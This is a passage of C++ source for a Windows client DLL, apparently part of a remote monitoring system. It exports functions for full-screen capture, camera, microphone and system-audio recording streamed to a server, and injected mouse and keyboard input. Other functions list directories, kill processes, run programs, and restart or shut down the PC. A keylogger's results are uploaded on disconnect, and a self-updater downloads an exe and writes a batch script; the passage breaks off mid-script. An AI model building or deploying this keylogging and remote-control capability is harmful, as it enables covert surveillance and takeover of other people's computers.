        ExecuteMouseMiddleClick(x,y);
    else
        ExecuteMouseLeftClick(x,y);
}

// 鼠标滚轮 delta：正数向上、负数向下（Windows WHEEL_DELTA=120 一格）
extern "C" /* [对外导出已停用] __declspec(dllexport) */
void InjectMouseWheel(int x,int y,int delta)
{
    ExecuteMouseWheel(x,y,(short)delta);
}

// 键盘单键：vk 为虚拟键码；down=1 按下，down=0 抬起（必须是成对调用）
extern "C" /* [对外导出已停用] __declspec(dllexport) */
void InjectKey(int vk,int down)
{
    INPUT in;
    ZeroMemory(&in,sizeof(in));
    in.type = INPUT_KEYBOARD;
    in.ki.wVk = (WORD)vk;
    in.ki.wScan = (WORD)MapVirtualKeyA((UINT)vk,MAPVK_VK_TO_VSC);
    in.ki.dwFlags = down ? 0 : KEYEVENTF_KEYUP;
    SendInput(1,&in,sizeof(in));
}

// 整屏尺寸
extern "C" /* [对外导出已停用] __declspec(dllexport) */
void GetScreenSize(int* w,int* h)
{
    if(w) *w = GetSystemMetrics(SM_CXSCREEN);
    if(h) *h = GetSystemMetrics(SM_CYSCREEN);
}

// 整屏抓帧，直接写成 24 位 BMP（无第三方依赖）。成功返回 1
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int CaptureScreenToBMP(const char* path)
{
    if(!path || !*path)
        return 0;

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    if(sw <= 0 || sh <= 0)
        return 0;

    unsigned char* buf = (unsigned char*)malloc((size_t)sw * (size_t)sh * 4);
    if(!buf)
        return 0;

    int w = 0, h = 0;
    if(!CaptureScreenBGRA(w,h,buf) || w <= 0 || h <= 0)
    {
        free(buf);
        LogDebug("CaptureScreenToBMP 抓屏失败");
        return 0;
    }

    FILE* f = fopen(path,"wb");
    if(!f)
    {
        free(buf);
        LogDebug("CaptureScreenToBMP 打开文件失败 path=%s",path);
        return 0;
    }

    int rowBytes = w * 3;
    int pad      = (4 - (rowBytes % 4)) % 4;
    int imgSize  = (rowBytes + pad) * h;

    BITMAPFILEHEADER fh;
    ZeroMemory(&fh,sizeof(fh));
    fh.bfType    = 0x4D42;
    fh.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);
    fh.bfSize    = fh.bfOffBits + imgSize;

    BITMAPINFOHEADER ih;
    ZeroMemory(&ih,sizeof(ih));
    ih.biSize        = sizeof(BITMAPINFOHEADER);
    ih.biWidth       = w;
    ih.biHeight      = h;
    ih.biPlanes      = 1;
    ih.biBitCount    = 24;
    ih.biCompression = BI_RGB;
    ih.biSizeImage   = imgSize;

    fwrite(&fh,1,sizeof(fh),f);
    fwrite(&ih,1,sizeof(ih),f);

    // BM 位图是自下而上的；CaptureScreenBGRA 给的是自上而下 BGRA
    static const unsigned char kPad[3] = { 0,0,0 };
    for(int y = h - 1; y >= 0; --y)
    {
        const unsigned char* src = buf + (size_t)y * (size_t)w * 4;
        for(int x = 0; x < w; ++x)
        {
            unsigned char bgr[3];
            bgr[0] = src[x * 4 + 0];
            bgr[1] = src[x * 4 + 1];
            bgr[2] = src[x * 4 + 2];
            fwrite(bgr,1,3,f);
        }
        if(pad)
            fwrite(kPad,1,pad,f);
    }

    fclose(f);
    free(buf);
    LogDebug("CaptureScreenToBMP 完成 %dx%d -> %s",w,h,path);
    return 1;
}

// 设置视频采集参数（下次 StartRecordEx / 摄像头启动时生效）
// w/h 传 0 表示保持当前值；fps 传 0 表示保持当前值
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int SetVideoParams(unsigned int w,unsigned int h,unsigned int fps)
{
    if(w)   g_cameraModeWidth  = w;
    if(h)   g_cameraModeHeight = h;
    if(fps) g_cameraModeFPS    = fps;
    LogDebug("SetVideoParams %ux%u@%u",g_cameraModeWidth,g_cameraModeHeight,g_cameraModeFPS);
    return 1;
}

// 查询当前视频采集参数
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int GetVideoParams(unsigned int* w,unsigned int* h,unsigned int* fps)
{
    if(w)   *w   = g_cameraModeWidth;
    if(h)   *h   = g_cameraModeHeight;
    if(fps) *fps = g_cameraModeFPS;
    return 1;
}

// 设置音频码率（Opus 麦克风 / 系统声音），0 表示保持
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int SetAudioBitrate(int opusBitrate,int sysBitrate)
{
    if(opusBitrate > 0) g_opusBitrate = opusBitrate;
    if(sysBitrate  > 0) g_sysBitrate  = sysBitrate;
    LogDebug("SetAudioBitrate opus=%d sys=%d",g_opusBitrate,g_sysBitrate);
    return 1;
}

// ============================================
// 导出函数
// ============================================
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int ConnectServer(const char* ip,unsigned short port,const char* account,const char* password,const char* yzm)
{
    #ifdef ENABLE_DEBUG_LOG
        EnterCriticalSection(&g_logCs);
        if(!g_log && GetEnvironmentVariableA("GDXY2_NO_DEBUG_FILES",NULL,0)==0)
        {
            g_log = fopen("Client_debug.txt","w");
        }
        LeaveCriticalSection(&g_logCs);
    #endif
    InitializeCriticalSection(&g_csDownloadConn);
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(g_net_connected)
        return 1;
    if(NetInit(ip,port))
    {
        strcpy(g_net_addr,ip);
        g_net_port = port;
        ZeroMemory(&g_p2pCoordServerAddr,sizeof(g_p2pCoordServerAddr));
        g_p2pCoordServerAddr.sin_family =AF_INET;
        g_p2pCoordServerAddr.sin_port =htons(P2P_COORD_PORT);
        g_p2pCoordServerAddr.sin_addr.s_addr =inet_addr(ip);
        InitUDP(ip,g_net_port);
        strncpy(g_account,account ? account : "",sizeof(g_account)-1);
        strncpy(g_password,password ? password : "",sizeof(g_password)-1);
        strncpy(g_yzm,yzm ? yzm : "",sizeof(g_yzm)-1);
        //心跳检测
        g_lastHeartbeatRecv = GetTickCount();
        g_lastHeartbeatSend = GetTickCount();
        if(!g_heartbeatRunning)
        {
            g_heartbeatRunning = 1;
            g_heartbeatThread = CreateThread(NULL,0,HeartbeatThread,NULL,0,NULL);
        }
        EnsureP2PStarted();
        LogDebug("客户端成功连接到服务端");
        return 1;
    }
    return 0;
}

extern "C" __declspec(dllexport)
void DisconnectServer(void)
{
    if(!g_isMasterInstance)
        return;
    InterlockedExchange(&g_manualDisconnect,1);
    LogDebug("断开服务器：手动断开开始");
    StopAndFlushKeylogger();//上传键盘监听结果
    // ==========================================
    // 1. 停止视频采集/编码/发送
    // ==========================================
    if(IsRecording())
    {
        StopRecord();
    }
    // ==========================================
    // 2. 停止视频UDP
    // ==========================================
    CloseUDPSocket();
    // ==========================================
    // 3. ֹͣP2P
    // ==========================================
    StopP2P();
    // ==========================================
    // 4. ֹͣTCP接收
    // ==========================================
    g_recvRunning = 0;
    if(g_net_socket != INVALID_SOCKET)
    {
        shutdown(g_net_socket,SD_BOTH);
    }
    if(g_recvThread)
    {
        WaitForSingleObject(g_recvThread,3000);
        CloseHandle(g_recvThread);
        g_recvThread = NULL;
    }
    // ==========================================
    // 5. 心跳
    // ==========================================
    g_heartbeatRunning = 0;
    if(g_heartbeatThread)
    {
        WaitForSingleObject(g_heartbeatThread,3000);
        CloseHandle(g_heartbeatThread);
        g_heartbeatThread = NULL;
    }
    // ==========================================
    // 6. TCP最终清理
    // ==========================================
    NetCleanup();
    LogDebug("断开服务器：手动断开完成");
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int RequestServerMode(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(!g_net_connected)
        return -1;
    if(!AuthenticateServer())
    {
        LogDebug("认证失败，无法请求模式");
        return -6;
    }
    if(!SendPacket(CMD_GET_MODE,NULL,0))
    {
        return -2;
    }
    WORD cmd;
    BYTE* payload = NULL;
    DWORD payloadLen = 0;
    if(!RecvPacket(&cmd,&payload,&payloadLen))
    {
        return -3;
    }
    if(cmd != CMD_MODE_RESULT)
    {
        if(payload)
            free(payload);
        return -4;
    }
    if(payloadLen != 1)
    {
        if(payload)
            free(payload);
        return -5;
    }
    g_server_mode = payload[0] - '0';
    free(payload);
    return g_server_mode;
}

extern "C" __declspec(dllexport)
int GetServerMode(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    return g_server_mode;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
void ForceIDR(void)
{
    if(!g_isMasterInstance)
        return;
    InterlockedExchange(&g_forceIDR,1);
    LogDebug("已请求强制关键帧");
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int StopRecvThread(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(!g_recvRunning)
        return 1;
    g_recvRunning = 0;
    if(g_recvThread)
    {
        shutdown(g_net_socket,SD_RECEIVE);
        DWORD dw = WaitForSingleObject(g_recvThread,3000);
        LogDebug("停止接收线程 等待时长=%u", dw);
        CloseHandle(g_recvThread);
        g_recvThread = NULL;
    }
    return 1;
}

extern "C" __declspec(dllexport)
int StartRecvThread(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(!g_net_connected)
        return 0;
    if(g_recvRunning)
        return 1;
    g_recvRunning = 1;
    g_recvThread = CreateThread(NULL,0,RecvThread,NULL,0,NULL);
    if(!g_recvThread)
    {
        g_recvRunning = 0;
        return 0;
    }
    SendOfflineAuthStatusPacket();
    return 1;
}

extern "C" __declspec(dllexport)
int IsRecvThreadRunning(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    return g_recvRunning ? 1 : 0;
}

extern "C" __declspec(dllexport)
int GetServerMessage(WORD* cmd,BYTE** data,DWORD* size)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(!cmd || !data || !size)
        return 0;
    EnterCriticalSection(&g_msg_cs);
    if(g_messages.empty())
    {
        LeaveCriticalSection(&g_msg_cs);
        return 0;
    }
    SERVER_MESSAGE msg = g_messages.front();
    g_messages.pop();
    LeaveCriticalSection(&g_msg_cs);
    *cmd = msg.cmd;
    *data = msg.data;
    *size = msg.size;
    return 1;
}

extern "C" __declspec(dllexport)
void ReleaseMessage(BYTE* data)
{
    if(!g_isMasterInstance)
        return;
    if(data)
        free(data);
}

static int CalcTargetBitrate(int width, int height, float fps)
{
    const double BASE_PIXELS_PER_SEC = 1280.0 * 720.0 * 30.0;
    const int    BASE_BITRATE        = 4000000;
    double pixelsPerSec = (double)width * height * fps;
    int bitrate = (int)(BASE_BITRATE * (pixelsPerSec / BASE_PIXELS_PER_SEC));
    if(bitrate < 256000)  bitrate = 256000;
    if(bitrate > 8000000) bitrate = 8000000;    
    return bitrate;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int StartRecordEx(const char* filename, int mode, int net_mode, const char* net_addr, USHORT net_port)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(g_running) return 0;
    memset(&g_netStat,0,sizeof(g_netStat));
    g_udpFrameId = 0;
    g_udpCompletedFrames = 0;
    g_net_mode = net_mode;
    if(WelsCreateSVCEncoder(&g_encoder)!=0) return -1;
    SEncParamExt param;
    g_encoder->GetDefaultParams(&param);
    float spatialFps = 30.0f;
    if(g_useCamera)
    {
        g_width  = g_cameraModeWidth;
        g_height = g_cameraModeHeight;
        param.fMaxFrameRate =(float)g_cameraModeFPS;
        spatialFps =(float)g_cameraModeFPS;
        int targetBr = CalcTargetBitrate(g_width, g_height, spatialFps);
        param.iTargetBitrate = targetBr;
        param.sSpatialLayers[0].iSpatialBitrate = targetBr;
        param.iComplexityMode = LOW_COMPLEXITY;
        LogDebug("使用摄像头模式 宽度=%u 高度=%u 帧率=%ufps 码率=%d bps", g_width, g_height, g_cameraModeFPS, targetBr);
    }
    else
    {
        g_width  = GetSystemMetrics(SM_CXSCREEN);
        g_height = GetSystemMetrics(SM_CYSCREEN);
        param.fMaxFrameRate = 30.0f;
        spatialFps = 30.0f;
        param.iTargetBitrate = 10000000;
        param.sSpatialLayers[0].iSpatialBitrate = 10000000;
        param.iComplexityMode = LOW_COMPLEXITY;
        LogDebug("桌面模式 宽度=%d 高度=%d 帧率=30fps 码率=%d bps", g_width, g_height, 10000000);
    }
    param.iUsageType = CAMERA_VIDEO_REAL_TIME;
    param.iPicWidth = g_width;
    param.iPicHeight = g_height;
    param.iRCMode = RC_BITRATE_MODE;
    param.iSpatialLayerNum = 1;
    param.iTemporalLayerNum = 1;
    param.sSpatialLayers[0].iVideoWidth = g_width;
    param.sSpatialLayers[0].iVideoHeight = g_height;
    param.sSpatialLayers[0].fFrameRate = spatialFps;
    // 关键修复：监控/桌面流必须有周期性 IDR，否则服务端解码器一旦失步就永久黑屏
    param.uiIntraPeriod = (unsigned int)(spatialFps > 0 ? spatialFps : 30);
    // 关键修复：禁止码控跳帧，跳掉的参考帧会让服务端解码器 dsRefLost 直接失步
    param.bEnableFrameSkip = false;
    int encRet =g_encoder->InitializeExt(&param);
    if(encRet != 0)
    {
        LogDebug("OpenH264 扩展初始化失败 返回值=%d", encRet);
        WelsDestroySVCEncoder(g_encoder);
        g_encoder = NULL;
        return -2;
    }
    int ySize=g_width*g_height;
    int uvSize=ySize/4;
    g_Y = (unsigned char*)malloc(ySize);
    g_U = (unsigned char*)malloc(uvSize);
    g_V = (unsigned char*)malloc(uvSize);
    if(!g_Y || !g_U || !g_V)
    {
        LogDebug(
            "视频缓冲区分配失败 Y分量=%p U分量=%p V分量=%p",
            g_Y,
            g_U,
            g_V
        );
        if(g_Y) free(g_Y);
        if(g_U) free(g_U);
        if(g_V) free(g_V);
        g_Y = NULL;
        g_U = NULL;
        g_V = NULL;
        if(g_encoder)
        {
            g_encoder->Uninitialize();
            WelsDestroySVCEncoder(g_encoder);
            g_encoder = NULL;
        }
        return -4;
    }
    memset(&g_pic,0,sizeof(g_pic));
    g_pic.iColorFormat=videoFormatI420;
    g_pic.iPicWidth=g_width;
    g_pic.iPicHeight=g_height;
    g_pic.iStride[0]=g_width;
    g_pic.iStride[1]=g_width/2;
    g_pic.iStride[2]=g_width/2;
    g_pic.pData[0]=g_Y;
    g_pic.pData[1]=g_U;
    g_pic.pData[2]=g_V;
    g_save_mode = mode;
    if(g_save_mode == 1 || g_save_mode == 2)
    {
        g_fp = fopen(filename,"wb");
        if(!g_fp) return -3;
    }
    else g_fp = NULL;
    g_running=1;
    LogDebug("录制开始 宽度=%d 高度=%d 模式=%d 网络模式=%d", g_width, g_height, mode, g_net_mode);
    g_thread=CreateThread(NULL,0,RecordThread,NULL,0,NULL);
    return 1;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int StartRecord(const char* filename, int mode)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    return StartRecordEx(filename, mode, 0, NULL, 0);
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
void StopRecord(void)
{
    if(!g_isMasterInstance)
        return;
    LogDebug("停止录制 开始 队列长度=%u", (unsigned)g_packets.size());
    if(!g_running) return;
    g_running = 0;
    if(g_thread)
    {
        if(WaitForSingleObject(g_thread,5000) == WAIT_TIMEOUT)
        {
            // 录制/摄像头采集可能卡在驱动里，这里不能无限等待，否则热更新会一直挂着
            LogDebug("录制线程 5 秒内未退出，继续后续清理");
        }
        CloseHandle(g_thread);
        g_thread = NULL;
    }
    CapStopThread();   // 兜底：录制线程异常未退出时也要停掉采集线程
    g_cursorTracking = 0;
    g_cursorThreadRunning = 0;
    if(g_cursorThread)
    {
        WaitForSingleObject(g_cursorThread,INFINITE);
        CloseHandle(g_cursorThread);
        g_cursorThread = NULL;
    }
    ClearPacketQueue();
    if(g_fp) { fclose(g_fp); g_fp = NULL; }
    if(g_lastFrame) { free(g_lastFrame); g_lastFrame = NULL; }
    if(g_Y)
    {
        free(g_Y);
        g_Y = NULL;
    }
    if(g_U)
    {
        free(g_U);
        g_U = NULL;
    }
    if(g_V)
    {
        free(g_V);
        g_V = NULL;
    }
    g_Y = NULL; g_U = NULL; g_V = NULL;
    if(g_encoder)
    {
        g_encoder->Uninitialize();
        WelsDestroySVCEncoder(g_encoder);
        g_encoder = NULL;
    }
    if(g_cameraRawBuffer)
    {
        free(g_cameraRawBuffer);
        g_cameraRawBuffer = NULL;
    }
    g_cameraBufferSize = 0;
    g_cameraFrameReady = FALSE;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int GetPacket(unsigned char** data, int* size)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(!data || !size) return 0;
    EnterCriticalSection(&g_cs);
    if(g_packets.empty()) { LeaveCriticalSection(&g_cs); return 0; }
    VIDEO_PACKET pkt = g_packets.front();
    LogDebug("获取数据包 大小=%d 入队前队列长度=%u", pkt.size, (unsigned)g_packets.size());
    g_packets.pop();
    LogDebug("弹出数据包 出队后队列长度=%u", (unsigned)g_packets.size());
    LeaveCriticalSection(&g_cs);
    *data = pkt.data; *size = pkt.size;
    return 1;
}

extern "C" __declspec(dllexport)
int GetMessageCount(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    int count;
    EnterCriticalSection(&g_msg_cs);
    count = (int)g_messages.size();
    LeaveCriticalSection(&g_msg_cs);
    return count;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
void ReleasePacket(unsigned char* data)
{
    if(!g_isMasterInstance)
        return;
    if(data) free(data);
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int GetPacketCount(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    int n;
    EnterCriticalSection(&g_cs);
    n = (int)g_packets.size();
    LeaveCriticalSection(&g_cs);
    return n;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int IsRecording(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    return g_running ? 1 : 0;
}

extern "C" __declspec(dllexport)
int IsNetConnected(void)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    return g_net_connected ? 1 : 0;
}

extern "C" __declspec(dllexport)
void ShutdownAll(void)
{
    if(!g_isMasterInstance)
        return;
    g_manualDisconnect = 1;
    g_reconnectRunning = 0;
    //停止心跳线程
    g_heartbeatRunning = 0;
    if(g_heartbeatThread)
    {
        WaitForSingleObject(g_heartbeatThread,3000);
        CloseHandle(g_heartbeatThread);
        g_heartbeatThread = NULL;
    }
    // 停止编码线程
    g_running = 0;
    if(g_thread)
    {
        if(WaitForSingleObject(g_thread,5000) == WAIT_TIMEOUT)
        {
            // 录制/摄像头采集可能卡在驱动里，这里不能无限等待，否则热更新会一直挂着
            LogDebug("录制线程 5 秒内未退出，继续后续清理");
        }
        CloseHandle(g_thread);
        g_thread = NULL;
    }
    //停止麦克风
    g_audioRunning = 0;
    stop_record();
    if(g_audioThread)
    {
        WaitForSingleObject(g_audioThread,3000);
        CloseHandle(g_audioThread);
        g_audioThread = NULL;
    }
    ClearAudioQueue();
    g_sysAudio.Stop();//停系统声音
    DestroyOpusEncoder();
    g_sysAudioRunning = 0;
    if(g_sysAudioThread)
    {
        g_sysAudioRunning = 0;
        WaitForSingleObject(g_sysAudioThread,3000);
        CloseHandle(g_sysAudioThread);
        g_sysAudioThread = NULL;
    }
    ClearSystemAudioQueue();
    DestroySysOpusEncoder();
    if(g_sysPcmBuffer)
    {
        free(g_sysPcmBuffer);
        g_sysPcmBuffer = NULL;
    }
    g_sysBufferedSamples = 0;
    // 停止摄像头
    if(g_cameraStarted)
    {
        StopCamera();
    }
    // 停止接收线程
    g_recvRunning = 0;
    if(g_net_socket != INVALID_SOCKET)
    {
        shutdown(g_net_socket,SD_BOTH);
    }
    if(g_recvThread)
    {
        WaitForSingleObject(g_recvThread,3000);
        CloseHandle(g_recvThread);
        g_recvThread = NULL;
    }
    if(g_reconnectThread)
    {
        WaitForSingleObject(g_reconnectThread,3000);
        CloseHandle(g_reconnectThread);
        g_reconnectThread = NULL;
    }
    EnterCriticalSection(&g_csGameFile);
    if (g_gameFile) {
        fclose(g_gameFile);
        g_gameFile = NULL;
    }
    LeaveCriticalSection(&g_csGameFile);
    EnterCriticalSection(&g_csGameDlState);
    g_gameDlState.isDownloading = false;
    LeaveCriticalSection(&g_csGameDlState);
    StopP2P();
    // 网络清理
    NetCleanup();
    // 下载连接清理
    EnterCriticalSection(&g_csDownloadConn);
    for(auto it = g_downloadConns.begin();it != g_downloadConns.end();++it)
    {
        DownloadConnContext* ctx =it->second;
        if(ctx &&
           ctx->socket != INVALID_SOCKET)
        {
            shutdown(ctx->socket,SD_BOTH);
        }
    }
    LeaveCriticalSection(&g_csDownloadConn);
    Sleep(500);
    DeleteCriticalSection(&g_csDownloadConn);
    // 摄像头缓存释放
    if(g_cameraRawBuffer)
    {
        free(g_cameraRawBuffer);
        g_cameraRawBuffer = NULL;
    }
    g_cameraBufferSize = 0;
    g_cameraFrameReady = FALSE;
    // OpenH264资源释放
    if(g_lastFrame)
    {
        free(g_lastFrame);
        g_lastFrame = NULL;
    }
    if(g_Y)
    {
        free(g_Y);
    }
    if(g_U)
    {
        free(g_U);
    }
    if(g_V)
    {
        free(g_V);
    }
    if(g_encoder)
    {
        g_encoder->Uninitialize();
        WelsDestroySVCEncoder(g_encoder);
        g_encoder = NULL;
    }
    // 文件关闭
    if(g_fp)
    {
        fclose(g_fp);
        g_fp = NULL;
    }
    LogDebug("全部关闭完成");
}

//扫描目录
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int RefreshDirectory(const char* path)
{
    if(!path || !path[0])
        return 0;
    EnterCriticalSection(&g_file_cs);
    g_fileList.clear();
    char search[MAX_PATH];
    _snprintf(search,sizeof(search),"%s\\*",path);
    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search,&fd);
    if(hFind == INVALID_HANDLE_VALUE)
    {
        LeaveCriticalSection(&g_file_cs);
        return 0;
    }
    do
    {
        if(strcmp(fd.cFileName,".") == 0 ||
           strcmp(fd.cFileName,"..") == 0)
        {
            continue;
        }
        FILE_INFO info;
        ZeroMemory(&info,sizeof(info));
        strncpy(info.name,fd.cFileName,MAX_PATH - 1);
        info.name[MAX_PATH - 1] = 0;
        _snprintf(info.fullPath,sizeof(info.fullPath),"%s\\%s",path,fd.cFileName);
        info.attributes = fd.dwFileAttributes;
        info.isDirectory = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ? 1 : 0;
        info.size = ((unsigned long long) fd.nFileSizeHigh << 32) | fd.nFileSizeLow;
        FormatFileTime(&fd.ftLastWriteTime,info.date,sizeof(info.date));
        g_fileList.push_back(info);
    }
    while(FindNextFileA(hFind,&fd));
    FindClose(hFind);
    int count = (int)g_fileList.size();
    LeaveCriticalSection(&g_file_cs);
    return count;
}

//获取文件数量
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int GetFileCount(void)
{
    EnterCriticalSection(&g_file_cs);
    int count = (int)g_fileList.size();
    LeaveCriticalSection(&g_file_cs);
    return count;
}

//获取指定文件信息
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int GetFileInfo(int index,FILE_INFO* info)
{
    if(!info)
        return 0;
    EnterCriticalSection(&g_file_cs);
    if(index < 0 || index >= (int)g_fileList.size())
    {
        LeaveCriticalSection(&g_file_cs);
        return 0;
    }
    *info = g_fileList[index];
    LeaveCriticalSection(&g_file_cs);
    return 1;
}

// ========== 输入法切换 ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
void SwitchInputMethod()
{
    qhsrf();
}

// ========== 进程查杀==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int KillProcessByName(const char* processName)
{
    if (!processName)
        return 0;
    return jsjc(processName);
}

// ========== 重启电脑 ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int RestartPC()
{
    return restartPC();
}

// ========== 关闭电脑 ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int ShutdownPC()
{
    return shutdownPC();
}

// ========== 执行程序 ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int RunProgram(const char* filePath, const char* progType)
{
    if (!filePath)
        return 0;
    return runProgram(filePath, progType);
}

// ========== 获取可见窗口进程信息 ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
const char* GetAppProcesses()
{
    return getAppProcesses();
}

// ========== 内存保护：启动/ֹͣ ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int SetMemoryGuard(int enable, int intervalMs)
{
    return startMemoryGuard(enable, intervalMs);
}

// ========== 内存保护：查询状态 ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int IsMemoryGuardRunning()
{
    return isMemoryGuardRunning();
}

// ========== 内存保护：手动扫描一次 ==========
extern "C" /* [对外导出已停用] __declspec(dllexport) */
int ScanBlacklistOnce()
{
    return scanOnce();
}

//获取版本号
extern "C" __declspec(dllexport)
const char* GetDllVersion()
{
    return CLIENT_DLL_VERSION;
}

extern "C" __declspec(dllexport)
int RequestDllDownload(void)
{
    return SendPacket(CMD_DLL_DOWNLOAD_REQ,NULL,0);
}
extern "C" __declspec(dllexport)
int MonitorExeUpdateCheck(const char* localVersion)
{
    if(!g_net_connected)
    {
        LogDebug("[EXE更新] 未连接服务器，跳过检查");
        return 0;
    }
    if(g_exeUpdState == EXE_UPD_DOWNLOADING || g_exeUpdState == EXE_UPD_READY)
    {
        LogDebug("[EXE更新] 更新流程进行中（状态=%ld），跳过重复检查",(long)g_exeUpdState);
        return 0;
    }
    ZeroMemory(g_exeUpdLocalVer,sizeof(g_exeUpdLocalVer));
    if(localVersion)
        strncpy(g_exeUpdLocalVer,localVersion,sizeof(g_exeUpdLocalVer) - 1);
    ZeroMemory(g_exeUpdRemoteVer,sizeof(g_exeUpdRemoteVer));
    g_exeUpdStartTick = GetTickCount();
    g_exeUpdLastDataTick = g_exeUpdStartTick;
    g_exeUpdState = EXE_UPD_CHECKING;
    if(!SendPacket(CMD_GET_EXE_VERSION,NULL,0))
    {
        g_exeUpdState = EXE_UPD_IDLE;
        LogDebug("[EXE更新] 发送版本查询失败");
        return 0;
    }
    LogDebug("[EXE更新] 已查询服务端 exe 版本，本地=%s",g_exeUpdLocalVer);
    return 1;
}

extern "C" __declspec(dllexport)
int MonitorExeUpdateQuery(int* state,int* percent,unsigned int* recvBytes,unsigned int* totalBytes,char* text,int textLen)
{
    DWORD now = GetTickCount();
    if(g_exeUpdState == EXE_UPD_CHECKING && (DWORD)(now - g_exeUpdStartTick) > EXE_UPD_CHECK_TIMEOUT)
    {
        g_exeUpdState = EXE_UPD_FAILED;
        LogDebug("[EXE更新] 版本查询超时");
    }
    if(g_exeUpdState == EXE_UPD_DOWNLOADING && (DWORD)(now - g_exeUpdLastDataTick) > EXE_UPD_DATA_TIMEOUT)
    {
        g_exeUpdState = EXE_UPD_FAILED;
        LogDebug("[EXE更新] 下载超时 recv=%ld total=%ld",(long)g_exeUpdRecv,(long)g_exeUpdTotal);
    }
    int st = g_exeUpdState;
    if(state)
        *state = st;
    if(percent)
        *percent = (int)g_exeUpdPercent;
    if(recvBytes)
        *recvBytes = (unsigned int)g_exeUpdRecv;
    if(totalBytes)
        *totalBytes = (unsigned int)g_exeUpdTotal;
    if(text && textLen > 0)
    {
        if(st == EXE_UPD_CHECKING)
            _snprintf(text,textLen,"正在检查服务端版本...");
        else if(st == EXE_UPD_DOWNLOADING)
            _snprintf(text,textLen,"正在下载 monitor_update.exe...");
        else if(st == EXE_UPD_READY)
            _snprintf(text,textLen,"下载完成，准备重启");
        else if(st == EXE_UPD_FAILED)
            _snprintf(text,textLen,"更新失败");
        else
            _snprintf(text,textLen,"已是最新版本");
        text[textLen - 1] = 0;
    }
    return st;
}

extern "C" __declspec(dllexport)
int MonitorExeUpdateApply(void)
{
    if(g_exeUpdState != EXE_UPD_READY)
    {
        LogDebug("[EXE更新] 当前状态=%ld，不允许应用更新",(long)g_exeUpdState);
        return 0;
    }
    char selfPath[MAX_PATH] = {0};
    if(!GetModuleFileNameA(NULL,selfPath,sizeof(selfPath)))
    {
        LogDebug("[EXE更新] 获取进程路径失败");
        return 0;
    }
    char dirPath[MAX_PATH] = {0};
    strncpy(dirPath,selfPath,sizeof(dirPath) - 1);
    char* lastSlash = strrchr(dirPath,'\\');
    if(!lastSlash)
    {
        LogDebug("[EXE更新] 路径解析失败: %s",selfPath);
        return 0;
    }
    lastSlash[1] = 0;
    const char* exeName = ExeUpdBaseName(selfPath);
    char dirNoSlash[MAX_PATH] = {0};
    strncpy(dirNoSlash,dirPath,sizeof(dirNoSlash) - 1);
    {
        int dl = (int)strlen(dirNoSlash);
        if(dl > 1 && dirNoSlash[dl - 1] == '\\')
            dirNoSlash[dl - 1] = 0;
    }

    char updPath[MAX_PATH] = {0};
    char exePath[MAX_PATH] = {0};
    char bakPath[MAX_PATH] = {0};
    char batPath[MAX_PATH] = {0};
    _snprintf(updPath,sizeof(updPath),"%s%s",dirPath,EXE_UPD_FILE);
    _snprintf(exePath,sizeof(exePath),"%s%s",dirPath,exeName);
    _snprintf(bakPath,sizeof(bakPath),"%s.bak",exePath);
    updPath[sizeof(updPath) - 1] = 0;
    exePath[sizeof(exePath) - 1] = 0;
    bakPath[sizeof(bakPath) - 1] = 0;

    if(GetFileAttributesA(updPath) == INVALID_FILE_ATTRIBUTES)
    {
        LogDebug("[EXE更新] 更新文件不存在: %s",updPath);
        return 0;
    }

    char tempDir[MAX_PATH] = {0};
    if(!GetTempPathA(sizeof(tempDir),tempDir))
        strncpy(tempDir,".\\",sizeof(tempDir) - 1);
    DWORD pid = GetCurrentProcessId();
    _snprintf(batPath,sizeof(batPath),"%sopen_upd_%lu.bat",tempDir,(unsigned long)pid);
    batPath[sizeof(batPath) - 1] = 0;

    FILE* fp = fopen(batPath,"wb");
    if(!fp)
    {
        LogDebug("[EXE更新] 创建更新脚本失败: %s",batPath);
        return 0;
    }
    fprintf(fp,"@echo off\r\n");
